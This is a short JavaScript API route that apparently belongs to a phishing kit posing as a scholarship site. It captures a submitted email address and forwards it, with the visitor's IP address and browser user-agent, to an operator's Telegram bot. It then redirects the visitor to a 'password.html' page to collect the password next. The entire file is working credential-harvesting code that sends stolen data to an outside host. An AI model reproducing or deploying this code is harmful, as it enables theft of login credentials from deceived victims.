export async function POST(req) {
  let email = "";
  try {
    const ct = (req.headers.get("content-type") || "").toLowerCase();
    if (ct.includes("application/json")) {
      const j = await req.json();
      email = j.identifier || j.email || "";
    } else {
      const text = await req.text();
      const p = new URLSearchParams(text);
      email = p.get("identifier") || p.get("email") || "";
    }
  } catch {}

  const token = process.env.TG_TOKEN || "";
  const chat = process.env.TG_CHAT || "";
  if (token && chat) {
    await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: chat,
        text: `stage: /submit_email\nemail: ${email}\nip: ${req.headers.get("x-forwarded-for") || ""}\nua: ${req.headers.get("user-agent") || ""}`,
      }),
    }).catch(() => {});
  }

  const loc = `https://merit-scholarship-l1k3.vercel.app/password.html?e=${encodeURIComponent(email)}`;
  return new Response(null, { status: 302, headers: { Location: loc } });
}
